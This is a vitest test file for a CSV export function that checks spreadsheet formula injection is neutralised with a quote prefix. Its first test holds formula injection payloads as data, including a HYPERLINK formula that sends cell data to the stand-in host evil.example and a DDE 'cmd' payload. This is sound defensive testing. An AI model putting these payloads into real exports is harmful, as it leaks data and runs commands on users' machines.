import { describe, expect, it } from 'vitest';

import { toCsv } from './csv';

describe('toCsv', () => {
  it('neutralises text cells that spreadsheets would run as formulas', () => {
    const csv = toCsv([
      {
        name: '=HYPERLINK("http://evil.example/?"&B2,"Detail")',
        code: '+SUM(9)',
        note: "@SUM(1+1)*cmd|' /C calc'!A0",
        dash: '-1+2',
        tab: '\tcmd',
        cr: '\rcmd',
        multiline: '=A1\nB',
      },
    ]);
    const [, row] = csv.split('\r\n');
    expect(row).toBe(
      [
        `"'=HYPERLINK(""http://evil.example/?""&B2,""Detail"")"`,
        `"'+SUM(9)"`,
        `"'@SUM(1+1)*cmd|' /C calc'!A0"`,
        `"'-1+2"`,
        `"'\tcmd"`,
        `"'\rcmd"`,
        `"'=A1\nB"`,
      ].join(','),
    );
  });

  it('keeps numbers (negative coordinates), booleans and plain text unchanged', () => {
    const csv = toCsv([{ lat: -6.2, lon: 106.8, active: false, name: 'KM Bahari Nusantara' }]);
    expect(csv).toBe('lat,lon,active,name\r\n-6.2,106.8,false,KM Bahari Nusantara');
  });

  it('escapes a formula prefix in the header row too', () => {
    expect(toCsv([{ '=x': 1 }]).split('\r\n')[0]).toBe(`"'=x"`);
  });
});
